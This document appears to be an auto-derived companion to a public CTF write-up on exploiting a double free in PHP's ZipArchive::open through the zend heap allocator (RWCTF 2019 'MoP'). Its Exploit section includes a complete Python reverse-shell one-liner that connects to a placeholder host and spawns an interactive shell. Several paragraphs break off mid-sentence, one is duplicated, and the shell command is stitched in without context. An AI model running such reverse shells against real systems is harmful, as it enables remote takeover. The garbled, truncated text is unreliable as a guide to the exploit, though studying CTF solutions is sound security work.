# pwn MoP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-15C56EC059E04C35`
> Repository: pwning/public-writeup
> Original path: rwctf2019/pwn_MoP/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/rwctf2019/pwn_MoP/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Rwctf 2019
**Difficulty:** 

## Description

We are given a PHP interpreter, along with the ability to run arbitrary PHP by sending a POST with a parameter rce which would be evald. All interesting (aka useful) functions are disabled (eg: shell_exec, popen, etc.) using a properly blacklisted disable_functions in disable.ini. We _are_ given a Dockerfile to run a copy of the remote service, so that is nice! There is a flag file, as well as a readflag file, which means we need to go from PHP-RCE to actual machine-code-RCE, and then run /readflag.

## Concept

Now we know that it doesn't set filename to NULL for the freed filename pointer in ZipArchive object. This leads to multiple frees as in ZipArchive open function. Reading the source, we realize that we can trigger this if there is a filename pointer already set, in which case we can repeatedly free it, as long as we cause the write to filename (happens after this) to fail. This can be done by causing the opening to fail (example using ZipArchive::EXCL). We will use this ability to perform multiple frees to get code execution. BTW, this exploit requires understanding and exploiting PHP's custom memory allocator -- the zend allocator.

## Objective

Reproduce the documented solution for pwn MoP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The bug
- The bug (command 2)
- Exploit
- Readflag Troubles

## Tools

python, file, git, docker

## Phases

### analysis: The bug

Strangely, they haven't given a diff of the php source, so we are first not sure if it is a 0-day or a 1-day that we need, or whether there is a bug introduced in the source by the organizers. Official php source can be found so we try to diff against master but that doesn't help, since too many files have changed. Looking at NEWS, we know that it is a relatively recent version of PHP. Lots of files are the same though, so we assume that is just a recent version with some changes made to it. To

Documented artifact:
HEAD detached at 37a8408e83
Changes not staged for commit:
    modified:   ext/zip/php_zip.c
    modified:   main/php_version.h
Untracked files:
    ext/standard/tttt.py
    sapi/.DS_Store

### analysis: The bug (command 2)

Strangely, they haven't given a diff of the php source, so we are first not sure if it is a 0-day or a 1-day that we need, or whether there is a bug introduced in the source by the organizers. Official php source can be found so we try to diff against master but that doesn't help, since too many files have changed. Looking at NEWS, we know that it is a relatively recent version of PHP. Lots of files are the same though, so we assume that is just a recent version with some changes made to it. To

Documented artifact:
--- a/ext/zip/php_zip.c
+++ b/ext/zip/php_zip.c
@@ -1380,7 +1380,6 @@ static ZIPARCHIVE_METHOD(open)
        }
        if (ze_obj->filename) {
                efree(ze_obj->filename);
-               ze_obj->filename = NULL;
        }

        intern = zip_open(resolved_path, flags, &err);
diff --git a/main/php_version.h b/main/php_version.h
index 24765617cb..66c0402e74 100644
--- a/main/php_version.h
+++ b/main/php_version.h
...
-#define PHP_VERSION "8.0.0-dev"
+#define PHP_VERSION "114514-realworld"

### exploitation: Exploit

1. Create multiple ZipArchive objects which will be used later in the exploit - we create 3 (for leaking and writing) 2. Make a new ZipArchive (say A), add file and close it 3. Repeat step2 - say ZipArchive B 4. Open B and A again 5. Call open on ZipArchive A again trying to open the same opened file in EXCLUSIVE mode (using ZipArchive::EXCL, this causes zip_open to fail) -> ze_obj->filename gets freed here followed by freeing of resolved path 6. Repeat step 5. In open, resolved_path points to t

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((">>>", 9999));f=os.dup2;f(s.fileno(),0);f(s.fileno(),1);f(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

### flag_recovery: Readflag Troubles

Running /readflag, we get a challenge-response style program where we need to prove we can write to it, and then it will give the flag: Unfortunately, notice the Alarm clock at the end? That is a SIGALRM event. Analyzing the binary, we see that it sets up the challenge, and places a 1 millisecond alarm on itself, which causes it to die immediately. Trying to run this via a python script that can read the challenge, compute the answer and reply back didn't work fast enough. So we wrote a solver i

```bash
# /readflag
Solve the easy challenge first
(((((570895)+(-670556))+(871129))-(-626997))-(746247))
input your answer: Alarm clock
```

**Expected:** we see that it sets up the challenge, and places a 1 millisecond alarm on itself, which causes it to die immediately.

## Source

- Repository: `pwning/public-writeup`
- Path: `rwctf2019/pwn_MoP/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/rwctf2019/pwn_MoP/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
